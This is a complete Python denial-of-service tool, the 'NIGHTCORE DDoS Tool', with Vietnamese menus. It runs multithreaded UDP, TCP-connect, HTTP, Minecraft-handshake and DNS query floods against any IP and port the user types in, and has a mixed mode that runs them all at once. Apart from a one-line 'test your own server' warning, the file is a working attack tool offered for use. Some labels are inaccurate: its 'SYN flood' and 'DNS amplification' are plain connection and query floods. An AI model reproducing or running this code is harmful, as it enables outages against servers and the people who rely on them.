#!/usr/bin/env python3
import os
import socket
import threading
import time
import struct
import sys
import random

# ===================== CẤU HÌNH =======================
STATS_INTERVAL = 1.0
MAX_THREADS = 2000
total_sent = 0
total_packets = 0
total_connections = 0
running = True
lock = threading.Lock()

# ===================== MÀU SẮC ========================
C1 = "\033[38;2;0;100;255m"
C2 = "\033[38;2;0;70;200m"
C3 = "\033[38;2;0;40;130m"
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
CYAN = "\033[96m"
WHITE = "\033[97m"
RESET = "\033[0m"

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def logo():
    print(f"""
{C1}╔══════════════════════════════════════════════════════════╗
{C2}║  {WHITE}███╗   ██╗██╗ ██████╗ ██╗  ██╗████████╗ ██████╗ ██████╗ ███████╗{C2}  ║
{C3}║  {WHITE}████╗  ██║██║██╔════╝ ██║  ██║╚══██╔══╝██╔════╝██╔══██╗██╔════╝{C3}  ║
{C1}║  {WHITE}██╔██╗ ██║██║██║  ███╗███████║   ██║   ██║     ██║  ██║█████╗  {C1}  ║
{C2}║  {WHITE}██║╚██╗██║██║██║   ██║██╔══██║   ██║   ██║     ██║  ██║██╔══╝  {C2}  ║
{C3}║  {WHITE}██║ ╚████║██║╚██████╔╝██║  ██║   ██║   ╚██████╗██████╔╝███████╗{C3}  ║
{C1}║  {WHITE}╚═╝  ╚═══╝╚═╝ ╚═════╝ ╚═╝  ╚═╝   ╚═╝    ╚═════╝╚═════╝ ╚══════╝{C1}  ║
{CYAN}╚══════════════════════════════════════════════════════════╝{RESET}
    """)

def show_menu():
    clear_screen()
    logo()
    print(f"""
{WHITE}╔{'═'*50}╗
║{' '*15}MENU TẤN CÔNG{' '*16}║
╠{'═'*50}╣
║  {GREEN}[1]{RESET} UDP Flood           {WHITE}(MẠNH NHẤT){RESET}
║  {GREEN}[2]{RESET} TCP SYN Flood       {WHITE}(MẠNH){RESET}
║  {GREEN}[3]{RESET} Minecraft Attack    {WHITE}(GAME){RESET}
║  {GREEN}[4]{RESET} HTTP Flood          {WHITE}(WEB){RESET}
║  {GREEN}[5]{RESET} DNS Amplification   {WHITE}(UDP){RESET}
║  {GREEN}[6]{RESET} Mixed Attack        {WHITE}(ALL){RESET}
║  {GREEN}[7]{RESET} Xem thông tin
║  {RED}[0]{RESET} Thoát
╚{'═'*50}╝
    """)

# ===================== UDP FLOOD (MẠNH NHẤT) =======================
def udp_flood(ip, port, threads):
    global total_sent, total_packets, running
    
    def udp_sender():
        global total_sent, total_packets
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024*1024)
            # Packet lớn để tăng bandwidth
            data = random.randbytes(8192)
            
            while running:
                try:
                    sock.sendto(data, (ip, port))
                    with lock:
                        total_sent += len(data)
                        total_packets += 1
                except:
                    pass
        except:
            pass
    
    print(f"{GREEN}[+] Khởi động UDP Flood với {threads} luồng...{RESET}")
    for _ in range(threads):
        threading.Thread(target=udp_sender, daemon=True).start()

# ===================== TCP SYN FLOOD =======================
def tcp_flood(ip, port, threads):
    global total_sent, total_packets, running
    
    def tcp_sender():
        global total_sent, total_packets
        while running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                sock.connect((ip, port))
                sock.send(random.randbytes(1024))
                sock.close()
                with lock:
                    total_sent += 1024
                    total_packets += 1
            except:
                pass
    
    print(f"{GREEN}[+] Khởi động TCP Flood với {threads} luồng...{RESET}")
    for _ in range(threads):
        threading.Thread(target=tcp_sender, daemon=True).start()

# ===================== MINECRAFT ATTACK =======================
def minecraft_attack(ip, port, threads):
    global total_sent, total_packets, total_connections, running
    
    def send_packet():
        global total_sent, total_packets, total_connections
        sock = None
        while running:
            try:
                if sock is None:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(2)
                    sock.connect((ip, port))
                    with lock:
                        total_connections += 1
                
                # Minecraft handshake packet
                ip_bytes = ip.encode()
                packet = b'\x00' + b'\x04' + struct.pack('>B', len(ip_bytes)) + ip_bytes + struct.pack('>H', port) + b'\x01'
                handshake = struct.pack('>B', len(packet)) + packet
                data = handshake + b'\x01\x00' + random.randbytes(4096)
                
                sock.sendall(data)
                with lock:
                    total_sent += len(data)
                    total_packets += 1
                
            except:
                if sock:
                    try:
                        sock.close()
                    except:
                        pass
                    sock = None
                time.sleep(0.01)
    
    print(f"{GREEN}[+] Khởi động Minecraft Attack với {threads} luồng...{RESET}")
    for _ in range(threads):
        threading.Thread(target=send_packet, daemon=True).start()

# ===================== HTTP FLOOD =======================
def http_flood(ip, port, threads):
    global total_sent, total_packets, running
    
    def http_sender():
        global total_sent, total_packets
        while running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                sock.connect((ip, port))
                
                request = f"""GET /{random.randint(1,999999)} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n"""
                sock.send(request.encode())
                with lock:
                    total_sent += len(request)
                    total_packets += 1
                sock.close()
            except:
                pass
    
    print(f"{GREEN}[+] Khởi động HTTP Flood với {threads} luồng...{RESET}")
    for _ in range(threads):
        threading.Thread(target=http_sender, daemon=True).start()

# ===================== DNS AMPLIFICATION =======================
def dns_flood(ip, port, threads):
    global total_sent, total_packets, running
    
    def dns_sender():
        global total_sent, total_packets
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            while running:
                try:
                    txid = random.randint(0, 65535)
                    header = struct.pack('>HHHHHH', txid, 0x0100, 1, 0, 0, 0)
                    domain = f"test{random.randint(1,9999)}.com"
                    qname = b''.join(struct.pack('B', len(part)) + part.encode() for part in domain.split('.'))
                    question = qname + b'\x00\x01\x00\x01'
                    packet = header + question
                    
                    sock.sendto(packet, (ip, port))
                    with lock:
                        total_sent += len(packet)
                        total_packets += 1
                except:
                    pass
        except:
            pass
    
    print(f"{GREEN}[+] Khởi động DNS Flood với {threads} luồng...{RESET}")
    for _ in range(threads):
        threading.Thread(target=dns_sender, daemon=True).start()

# ===================== MIXED ATTACK =======================
def mixed_attack(ip, port, threads_per_type):
    print(f"\n{YELLOW}[+] Khởi động Mixed Attack...{RESET}")
    udp_flood(ip, port, threads_per_type)
    tcp_flood(ip, port, threads_per_type)
    http_flood(ip, port, threads_per_type)
    dns_flood(ip, port, threads_per_type)
    minecraft_attack(ip, port, threads_per_type)

# ===================== STATS PRINTER (ĐÃ SỬA LỖI) =======================
def stats_printer():
    global total_sent, total_packets, total_connections, running
    
    # Khởi tạo biến
    prev_bytes = 0
    prev_packets = 0
    prev_time = time.time()
    
    while running:
        time.sleep(STATS_INTERVAL)
        
        with lock:
            curr_bytes = total_sent
            curr_packets = total_packets
            curr_conn = total_connections
        
        curr_time = time.time()
        elapsed = curr_time - prev_time
        
        if elapsed > 0:
            bytes_delta = curr_bytes - prev_bytes
            packets_delta = curr_packets - prev_packets
            
            mbps = (bytes_delta * 8) / (1024**2) / elapsed if bytes_delta > 0 else 0
            pps = packets_delta / elapsed if packets_delta > 0 else 0
            total_mb = curr_bytes / (1024**2)
            total_gb = curr_bytes / (1024**3)
            
            # In thống kê
            print(f"\r{CYAN}[{time.strftime('%H:%M:%S')}]{RESET} "
                  f"{GREEN}{mbps:.1f} Mbps{RESET} | "
                  f"{YELLOW}{pps:.0f} pps{RESET} | "
                  f"{BLUE}{total_mb:.0f} MB{RESET} | "
                  f"{WHITE}{total_gb:.2f} GB{RESET} | "
                  f"{RED}Conn: {curr_conn}{RESET}    ", end='', flush=True)
            
            prev_bytes = curr_bytes
            prev_packets = curr_packets
            prev_time = curr_time

# ===================== THÔNG TIN =======================
def show_info():
    clear_screen()
    logo()
    print(f"""
{CYAN}╔══════════════════════════════════════════════════════════╗
║  {WHITE}THÔNG TIN NIGHTCORE DDoS TOOL{CYAN}                         ║
╠══════════════════════════════════════════════════════════╣
║  {GREEN}Phiên bản:{WHITE} 4.0 - Tối ưu hiệu suất cao{CYAN}              ║
║  {GREEN}Tính năng:{WHITE}                                                ║
║    • UDP Flood - Mạnh nhất, packet 8KB                     ║
║    • TCP SYN Flood - Tấn công kết nối                      ║
║    • Minecraft Attack - Tấn công game server               ║
║    • HTTP Flood - Tấn công web server                      ║
║    • DNS Amplification - Tấn công DNS                      ║
║    • Mixed Attack - Tấn công tổng hợp                      ║
╠══════════════════════════════════════════════════════════╣
║  {YELLOW}⚠️  WARNING:{WHITE} Chỉ dùng để test máy chủ của chính bạn!{CYAN} ║
╚══════════════════════════════════════════════════════════╝
{RESET}""")
    input(f"\n{CYAN}Nhấn Enter để quay lại menu...{RESET}")

# ===================== MAIN =======================
def main():
    global running, total_sent, total_packets, total_connections
    
    while True:
        show_menu()
        choice = input(f"\n{CYAN}NIGHTCORE >> {RESET}").strip()
        
        if choice == '0':
            running = False
            print(f"\n{RED}Đang dừng...{RESET}")
            time.sleep(1)
            sys.exit(0)
        
        elif choice == '7':
            show_info()
            continue
        
        # Lấy thông tin target
        clear_screen()
        logo()
        
        ip = input(f"{GREEN}IP Target: {RESET}").strip()
        port = int(input(f"{GREEN}Port Target: {RESET}").strip())
        
        # Đề xuất port theo loại tấn công
        if choice == '3':  # Minecraft
            port = 25565 if port == 0 else port
            print(f"{YELLOW}[!] Minecraft mặc định port 25565{RESET}")
        elif choice == '4':  # HTTP
            port = 80 if port == 0 else port
            print(f"{YELLOW}[!] HTTP mặc định port 80{RESET}")
        elif choice == '5':  # DNS
            port = 53 if port == 0 else port
            print(f"{YELLOW}[!] DNS mặc định port 53{RESET}")
        
        threads = int(input(f"{GREEN}Số luồng (1-2000): {RESET}").strip() or "500")
        threads = min(threads, MAX_THREADS)
        
        print(f"\n{YELLOW}[!] Bắt đầu tấn công {ip}:{port} với {threads} luồng{RESET}")
        print(f"{RED}[!] Nhấn Ctrl+C để dừng{RESET}\n")
        
        # Reset counters
        total_sent = 0
        total_packets = 0
        total_connections = 0
        running = True
        
        # Khởi động stats
        stats_thread = threading.Thread(target=stats_printer, daemon=True)
        stats_thread.start()
        
        # Chọn loại tấn công
        if choice == '1':
            udp_flood(ip, port, threads)
        elif choice == '2':
            tcp_flood(ip, port, threads)
        elif choice == '3':
            minecraft_attack(ip, port, threads)
        elif choice == '4':
            http_flood(ip, port, threads)
        elif choice == '5':
            dns_flood(ip, port, threads)
        elif choice == '6':
            threads_per_type = max(1, threads // 5)
            mixed_attack(ip, port, threads_per_type)
        else:
            print(f"{RED}Lựa chọn không hợp lệ!{RESET}")
            time.sleep(1)
            continue
        
        # Chờ Ctrl+C
        try:
            while running:
                time.sleep(1)
        except KeyboardInterrupt:
            running = False
            print(f"\n\n{RED}[!] Đã dừng tấn công{RESET}")
            print(f"{GREEN}[+] Tổng dữ liệu đã gửi: {total_sent/(1024**2):.2f} MB{RESET}")
            print(f"{GREEN}[+] Tổng packet đã gửi: {total_packets}{RESET}")
            input(f"\n{CYAN}Nhấn Enter để quay lại menu...{RESET}")

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{RED}Thoát...{RESET}")
        sys.exit(0)
    except Exception as e:
        print(f"{RED}Lỗi: {e}{RESET}")
        sys.exit(1)